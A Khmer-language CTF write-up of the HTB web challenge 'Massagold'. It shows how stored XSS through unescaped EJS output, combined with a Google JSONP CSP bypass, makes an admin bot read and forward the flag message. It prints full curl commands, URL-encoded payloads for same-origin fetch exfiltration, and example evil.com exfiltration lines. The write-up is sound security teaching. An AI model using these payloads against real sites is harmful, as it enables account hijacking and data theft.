---
title: "Cyber Apocalypse HTB — Massagold"
date: 2026-07-29
author: YUN Mony
lang: km
categories: [ctf,htb]
description: "កំណត់ត្រាដោះស្រាយ Massagold តាម Stored XSS និង CSP bypass។"
tags:
  - htb ctf
---
| ព័ត៌មាន | តម្លៃ |
| -------------- | ---------------------------------------------------------- |
| **ប្រភេទ** | Web |
| **ឈ្មោះ** | Massagold |
| **កម្រិត** | ដាក់ថា “Very Easy” តែខ្ញុំមិនមានអារម្មណ៍ថាងាយប៉ុណ្ណឹងទេ LOL |
| **បច្ចេកវិទ្យា** | Express.js + EJS + SQLite + Playwright Firefox bot |
| **Flag** | `HTB{m3554g3_1n_7h3_cu570dy_ch41n_<REDACTED>}` |
| **អ្នកសរសេរ** | chmakorkrich |

Challenge នេះជាកម្មវិធីផ្ញើសារក្នុងបរិយាកាសសម័យមជ្ឈិមសម័យ។ អ្នកប្រើអាចផ្ញើ «សំបុត្របិទត្រា» ទៅគ្នា។ ចំណុចសំខាន់គឺ **admin bot** នឹងបើកសំបុត្រដែលផ្ញើទៅ `admin` ដោយស្វ័យប្រវត្តិ។ Flag ស្ថិតក្នុង inbox របស់ admin ជាសារពី `archivist`។ ការងារខ្ញុំគឺរកវិធីអានសារដែលមិនបានផ្ញើមកខ្ញុំ។

## 1. ពិនិត្យ source code
ខ្ញុំមើល source code មុន ដើម្បីយល់ថា flag ស្ថិតនៅណា និង app ដំណើរការយ៉ាងម៉េច។

ខ្ញុំមិនមានមូលដ្ឋាន coding ខ្លាំងទេ ដូច្នេះខ្ញុំប្រើ AI ជួយអាន code និងរកចំណុចគួរឱ្យសង្ស័យ។ នេះជារចនាសម្ព័ន្ធ folder៖

```
├── app/
│   ├── server.js              # Express server (port 3000)
│   ├── routes.js              # Route definitions
│   ├── db.js                  # SQLite database layer
│   ├── controllers/
│   │   ├── authController.js  # Login/Register (bcrypt, parameterized queries)
│   │   └── messageController.js # Send/Read messages ⚠️
│   ├── middleware/auth.js     # Session auth guard
│   ├── views/
│   │   ├── message.ejs        # ⚠️ THE culprit — unescaped output
│   │   ├── inbox.ejs          # Message listing (escaped, boring, safe)
│   │   ├── new-message.ejs    # Compose form
│   │   └── partials/
│   │       ├── head.ejs
│   │       └── nav.ejs
│   └── public/
│       ├── compose.js         # Client-side form handler
│       └── message.js         # Seal open/close UI
├── bot/
│   └── bot.js                 # Playwright admin bot
├── entrypoint.js              # DB seeder — stores flag in message #1
├── Dockerfile
├── docker-compose.yml
└── config/
    ├── nginx.conf             # Reverse proxy (port 80 → 3000)
    └── supervisord.conf       # Process manager
```

### ចំណុចដែលចាប់ផ្ដើមយល់
ក្រោយមើល `entrypoint.js` ខ្ញុំឃើញថា app អាន flag ពី `/flag.txt` ហើយដាក់វាជាសារដំបូងក្នុង database៖
```javascript
const flag = fs.readFileSync('/flag.txt', 'utf8').trim();

// Create users: admin, archivist, scribe, ravenmaster, minstrel, alchemist
const users = {};
for (const username of ['admin', 'archivist', 'scribe', 'ravenmaster', 'minstrel', 'alchemist']) {
    users[username] = await createUser(username);
}

// Message #1 — THE FLAG
await createMessage(
    users.archivist,    // sender_id = 2
    users.admin,        // recipient_id = 1
    `Archive notice:\n\nThe sealed royal record reads:\n${flag}`
);
```
**Flag គឺសារលេខ 1 ពី `archivist` ទៅ `admin`។** ឥឡូវខ្ញុំដឹងទីតាំងវាហើយ តែត្រូវរកផ្លូវអានវា។

ខ្ញុំគិតបានពីរផ្លូវ៖

1. អានសាររបស់ admin ផ្ទាល់ ប៉ុន្តែការពិនិត្យ `recipient_id` រារាំង។
2. ធ្វើឱ្យ browser របស់ admin អានសារនោះ ហើយផ្ញើមកខ្ញុំវិញ តាម XSS។

## 2. រកចំណុចខ្សោយ

### Bug ទី 1 — EJS output មិនបាន escape បង្ក Stored XSS

**File៖** `app/views/message.ejs`, បន្ទាត់ទី 17៖
```ejs
<pre class="letter-copy"><%- message.content %></pre>
```

`<%-` ជា EJS output ដែល **មិន escape**។ វាដាក់ raw HTML ចូលទំព័រផ្ទាល់។ Template ផ្សេងៗប្រើ `<%=` ដែល escape input។ ភាពខុសគ្នានេះច្បាស់ណាស់៖
```ejs
<%= message.sender_username %>   <!-- escaped — well-behaved -->
<%= message.created_at %>         <!-- escaped — well-behaved -->
<%- message.content %>            <!-- RAW — the troublemaker -->
```
**លទ្ធផល៖** HTML/JavaScript ក្នុងសាររបស់ខ្ញុំអាចត្រូវបាន render ក្នុង browser របស់អ្នកទទួល។ នេះជា Stored XSS។

### Bug ទី 2 — Admin bot បើកសារដែលទទួលបាន

**File៖** `app/controllers/messageController.js`៖
```javascript
async function sendMessage(req, res, next) {
    // ... validation and insert ...

    if (recipient.username === 'admin') {
        enqueueMessageVisit(result.lastID);  // Bot visits any message sent to admin!
    }

    res.redirect('/');
}
```
**File៖** `bot/bot.js`៖
```javascript
async function visitMessage(messageId) {
    const browser = await firefox.launch({ headless: true });
    const context = await browser.newContext();

    try {
        const page = await context.newPage();
        const targetUrl = appUrl(`/messages/${encodeURIComponent(messageId)}`);

        await loginAsAdmin(page);  // Logs in with credentials from /app/admin_credentials.json
        await page.goto(targetUrl, { waitUntil: 'load', timeout: 10000 });
        await page.waitForTimeout(2000);  // 2 second execution window
    } finally {
        await context.close();
        await browser.close();
    }
}
```

ពេលខ្ញុំផ្ញើសារទៅ `admin` bot បើក headless Firefox ហើយ login ជា admin។ JavaScript ក្នុងសារនោះនឹងដំណើរការក្នុង session របស់ admin។

### Bug ទី 3 — CSP អនុញ្ញាត Google API

**Content-Security-Policy header៖**
```
default-src 'self';
script-src 'self' https://www.googleapis.com;
style-src 'self';
img-src 'self' data:;
font-src 'self' data:;
connect-src 'self';
object-src 'none';
form-action 'self';
frame-ancestors 'none'
```
![](/assets/img/images/massagold-1.webp)

| Directive | Value | អត្ថន័យ |
|---|---|---|
|`script-src`|`'self' https://www.googleapis.com`|រារាំង inline script ប៉ុន្តែអនុញ្ញាត script ពី Google domain នេះ|
|`connect-src`|`'self'`|អនុញ្ញាត `fetch()`/XHR ទៅ origin ដូចគ្នា|
|`form-action`|`'self'`|អនុញ្ញាត submit form ទៅ origin ដូចគ្នា|
|`img-src`|`'self' data:`|រារាំងរូបពី origin ខាងក្រៅ|
|`style-src`|`'self'`|រារាំង style ដែលមិនបានអនុញ្ញាត|
|`object-src`|`'none'`|រារាំង `<object>` និង `<embed>`|
|`frame-ancestors`|`'none'`|រារាំងការដាក់ app ក្នុង `<iframe>`|
|**មិនកំណត់**|`base-uri`|អាចបញ្ចូល `<base>` បាន ប៉ុន្តែខ្ញុំមិនត្រូវការវាក្នុងលំហាត់នេះ|
|**មិនកំណត់**|`'unsafe-inline'` ក្នុង `script-src`|Inline event handler ដូចជា `onclick` និង `onerror` ត្រូវបានរារាំង|

ចំណុចដែលខ្ញុំចាប់អារម្មណ៍គឺ `https://www.googleapis.com`។ Google Custom Search JSON API ទទួល parameter `callback` ហើយបញ្ចូលតម្លៃវាក្នុង JavaScript response។ ខ្ញុំអាចប្រើវាដើម្បីឱ្យ browser ផ្ទុក script ដែល CSP អនុញ្ញាត។

## 3. ចាប់ផ្ដើមសាក

### ទិដ្ឋភាព app
នេះជាទំព័រក្រោយខ្ញុំចុះឈ្មោះ និង login។
![](/assets/img/images/massagold-2.webp)
### ជំហានទី 1 — សាកបំបែក HTML context
មុនសាក payload ពេញ ខ្ញុំផ្ញើសារមួយទៅខ្លួនឯង ដើម្បីពិនិត្យថាអាចចេញពី HTML context ដើមបានឬអត់៖
ពាក្យបញ្ជា `curl`៖
```bash
curl -X POST http://TARGET:PORT/messages \
  -b cookies.txt \
  --data-urlencode 'to_username=YOUR_USER' \
  --data-urlencode 'content=</pre></div></section></main><h1>INJECTED</h1>'
```
ខ្ញុំទទួលបានសារពីខ្លួនឯង៖
![](/assets/img/images/massagold-3.webp)
ពេលបើកសារ ខ្ញុំឃើញលទ្ធផល៖

```html
<!-- Before injection -->
<pre class="letter-copy">[USER_CONTENT]</pre>

<!-- After injection -->
<pre class="letter-copy"></pre></div></section></main><h1>INJECTED</h1></pre>
```

![](/assets/img/images/massagold-4.webp)

`</pre>` បិទ `pre` element។ `</div></section></main>` បិទ container ខាងក្រៅ ហើយ `<h1>` របស់ខ្ញុំលេចក្នុង `<body>`។ នេះបញ្ជាក់ថាអាចបំបែក HTML context បាន។

**គន្លឹះ៖** បើប្រើ Burp Suite ត្រូវ URL encode content payload ឱ្យត្រឹមត្រូវដោយចុច `Ctrl+U`៖
![](/assets/img/images/massagold-5.webp)
![](/assets/img/images/massagold-6.webp)
រូបខាងលើជាលទ្ធផលក្រោយខ្ញុំបញ្ចូល JSONP script។

### ជំហានទី 2 — សាក Google JSONP
ខ្ញុំអាច debug script ដោយផ្ញើសារទៅខ្លួនឯងជាមុន។

បន្ទាប់មក ខ្ញុំសាកមើលថា Google Custom Search API នឹងបញ្ចូល callback របស់ខ្ញុំក្នុង response ឬអត់៖
```bash
curl -s "https://www.googleapis.com/customsearch/v1?callback=alert(1)&key=x&cx=x&q=test"
```

**Response៖**
```javascript
// API callback
alert(1)({
  "error": {
    "code": 400,
    "message": "Invalid JSONP callback name: 'alert(1)'; only alphabet, number, '_', '$', '.', '[' and ']' are allowed.",
    ...
  }
});
```

Google ប្រាប់ថាឈ្មោះ callback មិនត្រឹមត្រូវ ប៉ុន្តែនៅតែបញ្ចូលវាក្នុង response ជា `alert(1)({...error...})`។ នេះជា JavaScript ដែល browser អាចដំណើរការ ពេលផ្ទុកតាម `<script src>`។

### ជំហានទី 3 — សាក CSP bypass

ខ្ញុំផ្ញើ XSS payload សាមញ្ញទៅ admin ដើម្បីសាក៖
```bash
curl -X POST http://TARGET:PORT/messages \
  -b cookies.txt \
  --data-urlencode 'to_username=admin' \
  --data-urlencode 'content=</pre></div></section></main><script src="https://www.googleapis.com/customsearch/v1?callback=alert('chmakorkrich is HERE!')&key=x&cx=x&q=x"></script>'
```
![](/assets/img/images/massagold-7.webp)

ពេល admin bot បើកសារ browser ផ្ទុក script ពី Google ហើយដំណើរការ `alert('chmakorkrich is here')` ក្នុង context របស់ admin។ CSP អនុញ្ញាត `<script src>` នេះព្រោះវាមកពី `www.googleapis.com`។

### ជំហានទី 4 — ពិនិត្យ same-origin fetch

ក្រោយ XSS ដំណើរការ ខ្ញុំសាកថា `fetch()` ទៅ endpoint ក្នុង app អាចប្រើបានឬអត់ ព្រោះ CSP កំណត់ `connect-src 'self'`៖
```bash
# URL-decoded callback:
# fetch('/messages',{method:'POST',body:new URLSearchParams({to_username:'chmakorkrich',content:'PROOF'})})

curl -X POST http://TARGET:PORT/messages \
  -b cookies.txt \
  --data-urlencode 'to_username=admin' \
  --data-urlencode 'content=</pre></div></section></main><script src="https://www.googleapis.com/customsearch/v1?callback=fetch%28%27%2Fmessages%27%2C%7Bmethod%3A%27POST%27%2Cbody%3Anew%20URLSearchParams%28%7Bto_username%3A%27admin%27%2Ccontent%3A%27PROOF%27%7D%29%7D%29&key=x&cx=x&q=x"></script>'
```
Payload នេះត្រូវផ្ញើទៅ `admin`។ បើ bot ដំណើរការ XSS សារសាកល្បងនឹងមកដល់ inbox របស់ខ្ញុំ។
![](/assets/img/images/massagold-8.webp)
ខ្ញុំទទួលបានសារដែល bot បង្កើត៖
![](/assets/img/images/massagold-9.webp)

**លទ្ធផល៖** Inbox របស់ខ្ញុំមានសារដែលមាន content `PROOF`។ នេះបញ្ជាក់ថា same-origin POST ដំណើរការ។ ឥឡូវខ្ញុំអាចភ្ជាប់ជំហានទាំងអស់ដើម្បីយក flag។

### ជំហានទី 5 — បញ្ហាជាមួយ Promise chain
ការសាកដំបូងរបស់ខ្ញុំជាមួយ `.then()` មើលទៅដូចជាបរាជ័យ។ ក្រោយពិនិត្យបន្ថែម ខ្ញុំយល់ថាកើតអ្វីឡើង៖

**របៀប Google ហៅ callback៖**
```javascript
// My callback: fetch('/messages',{method:'POST',...})
// Google returns:
fetch('/messages',{method:'POST',...})({...error...});
//                     ↑ fetch runs        ↑ TypeError happens here
```

សម្រាប់ `fetch()` ធម្មតា៖

1. `fetch('/messages', {...})` ដំណើរការ ហើយ POST ចេញទៅ server។
2. `({...error...})` ព្យាយាមហៅ Promise ដែល `fetch()` ផ្ដល់មក ដូចជា function ហើយបង្ក TypeError។
3. ប៉ុន្តែ POST ត្រូវបានផ្ញើរួចហើយ ដូច្នេះសារនៅតែទៅដល់។

សម្រាប់ `.then()` chain៖
```javascript
// My callback: fetch('/messages/1').then(r=>r.text()).then(t=>...)
// Google returns:
fetch('/messages/1').then(r=>r.text()).then(t=>...)({...error...});
//                     ↑ callbacks get registered   ↑ TypeError happens here
```
1. `fetch('/messages/1')` ផ្ញើ GET។
2. `.then(...)` ចុះឈ្មោះ callback ហើយផ្ដល់ Promise ថ្មី។
3. `({...error...})` ព្យាយាមហៅ Promise នោះ ហើយបង្ក TypeError។
4. Callback ដែលបានចុះឈ្មោះនៅតែដំណើរការ ពេល GET response មកដល់។


## 4. Payload ដែលខ្ញុំប្រើ

### Payload 1 — បញ្ជាក់ XSS
បញ្ជាក់ថា bot បើកសារ ហើយ script ដំណើរការ៖

**JavaScript៖**
```javascript
fetch('/messages',{method:'POST',body:new URLSearchParams({to_username:'YOUR_USER',content:'XSS_CONFIRMED'})})
```

**URL-encoded callback៖**
```
fetch%28%27%2Fmessages%27%2C%7Bmethod%3A%27POST%27%2Cbody%3Anew%20URLSearchParams%28%7Bto_username%3A%27YOUR_USER%27%2Ccontent%3A%27XSS_CONFIRMED%27%7D%29%7D%29
```

**Content ពេញរបស់សារ៖**
```html
</pre></div></section></main><script src="https://www.googleapis.com/customsearch/v1?callback=fetch%28%27%2Fmessages%27%2C%7Bmethod%3A%27POST%27%2Cbody%3Anew%20URLSearchParams%28%7Bto_username%3A%27YOUR_USER%27%2Ccontent%3A%27XSS_CONFIRMED%27%7D%29%7D%29&key=x&cx=x&q=x"></script>
```

### Payload 2 — អាន inbox របស់ admin
ទាញទំព័រ inbox ហើយផ្ញើមកខ្ញុំវិញ៖

**JavaScript៖**
```javascript
fetch('/').then(function(r){return r.text()}).then(function(t){
  fetch('/messages',{method:'POST',body:new URLSearchParams({
    to_username:'YOUR_USER',
    content:t.substring(0,500)
  })})
})
```

**URL-encoded callback៖**
```
fetch%28%27%2F%27%29.then%28function%28r%29%7Breturn%20r.text%28%29%7D%29.then%28function%28t%29%7Bfetch%28%27%2Fmessages%27%2C%7Bmethod%3A%27POST%27%2Cbody%3Anew%20URLSearchParams%28%7Bto_username%3A%27YOUR_USER%27%2Ccontent%3At.substring%280%2C500%29%7D%29%7D%29%7D%29
```

### Payload 3 — ផ្ញើ flag មកវិញ
អានសារលេខ 1 ហើយផ្ញើ **HTML ទាំងមូល** មកខ្ញុំ។ Flag ស្ថិតនៅជ្រៅក្នុង HTML ក្រោយផ្នែក navigation, seal និង letter-meta។

**JavaScript៖**
```javascript
fetch('/messages/1').then(function(r){return r.text()}).then(function(t){
  fetch('/messages',{method:'POST',body:new URLSearchParams({
    to_username:'YOUR_USER',
    content:t
  })})
})
```

**URL-encoded callback៖**
```
fetch%28%27%2Fmessages%2F1%27%29.then%28function%28r%29%7Breturn%20r.text%28%29%7D%29.then%28function%28t%29%7Bfetch%28%27%2Fmessages%27%2C%7Bmethod%3A%27POST%27%2Cbody%3Anew%20URLSearchParams%28%7Bto_username%3A%27YOUR_USER%27%2Ccontent%3At%7D%29%7D%29%7D%29
```

**Content ពេញរបស់សារ៖**
```html
</pre></div></section></main><script src="https://www.googleapis.com/customsearch/v1?callback=fetch%28%27%2Fmessages%2F1%27%29.then%28function%28r%29%7Breturn%20r.text%28%29%7D%29.then%28function%28t%29%7Bfetch%28%27%2Fmessages%27%2C%7Bmethod%3A%27POST%27%2Cbody%3Anew%20URLSearchParams%28%7Bto_username%3A%27YOUR_USER%27%2Ccontent%3At%7D%29%7D%29%7D%29&key=x&cx=x&q=x"></script>
```

ក្រោយផ្ញើ payload ខ្ញុំទទួលសារពី admin bot៖
![](/assets/img/images/massagold-10.webp)
ពេលបើកវា HTML មើលទៅដូចសំបុត្របិទត្រាជាន់គ្នា។
![](/assets/img/images/massagold-11.webp)
ខ្ញុំចុច `Ctrl+U` ហើយ scroll ចុះក្រោម ដើម្បីរក flag។
![](/assets/img/images/massagold-12.webp)

## 5. ដំណើរការទាំងមូល

1. ខ្ញុំចុះឈ្មោះ account ហើយផ្ញើសារដែលមាន XSS payload ទៅ `admin`។
2. Express រក្សាទុកសារ។ ព្រោះអ្នកទទួលជា `admin` app ក៏ហៅ bot ឱ្យបើកសារនោះ។
3. Bot បើក headless Firefox, login ជា admin ហើយចូល `/messages/{id}`។
4. EJS render payload ជា HTML។ Browser ផ្ទុក `<script src>` ពី Google endpoint ដែល CSP អនុញ្ញាត។
5. Google response ហៅ callback ដែលមាន JavaScript របស់ខ្ញុំ។ Code នោះដំណើរការក្នុង session របស់ admin។
6. `fetch('/messages/1')` អានសារដែលមាន flag ហើយ `fetch('/messages', {method: 'POST', ...})` ផ្ញើ HTML នោះទៅ inbox របស់ខ្ញុំ។
7. ខ្ញុំបើកសារថ្មី ហើយរក flag ក្នុង HTML។

## 6. អ្វីដែលខ្ញុំរៀនបាន
លំហាត់នេះជួយឱ្យខ្ញុំយល់ថា Stored XSS និង CSP ដែលអនុញ្ញាត JSONP endpoint អាចភ្ជាប់គ្នាជាខ្សែវាយប្រហារ។

### Technique ដែលប្រើបាន

| Technique | អ្វីដែលវាធ្វើ |
|---|---|
|**Stored XSS តាម `<%-`**|EJS output មិន escape ធ្វើឱ្យ raw HTML/JS ចូលទំព័រ|
|**បំបែក HTML context**|`</pre></div></section></main>` បិទ container ដើម|
|**Google JSONP CSP bypass**|`script-src` អនុញ្ញាត `www.googleapis.com` ហើយ `callback` ត្រូវបានបញ្ចូលក្នុង JavaScript response|
|**Same-origin fetch**|`connect-src 'self'` អនុញ្ញាត `fetch()` ទៅ endpoint ក្នុង app|
|**Admin bot**|Session របស់ admin អាន flag ហើយផ្ញើវាមកខ្ញុំ|

### អ្វីដែលខ្ញុំសាក តែមិនបានលទ្ធផល

| ការសាក | មូលហេតុ |
|---|---|
|`<script>alert(1)</script>`|`script-src` គ្មាន `'unsafe-inline'` ដូច្នេះ inline script ត្រូវបានរារាំង|
|`<img onerror="...">`|CSP រារាំង inline event handler|
|`<svg onload="...">`|CSP រារាំង inline event handler ដូចគ្នា|
|`fetch('http://evil.com')`|`connect-src 'self'` រារាំង request ទៅ origin ខាងក្រៅ|
|`<img src="http://evil.com/?data=...">`|`img-src 'self' data:` រារាំងរូបពី origin ខាងក្រៅ|
|អានសាររបស់ admin ផ្ទាល់ (IDOR)|`WHERE messages.recipient_id = ?` រារាំងការអានសាររបស់ user ផ្សេង|
|SQL injection|Query ប្រើ parameter `?` ដូច្នេះខ្ញុំមិនរកឃើញ SQLi តាមផ្លូវនេះ|
|Path traversal|ខ្ញុំមិនរកឃើញផ្លូវឆ្លងកាត់ការគ្រប់គ្រង path របស់ `express.static`|



អរគុណដែលអាន!
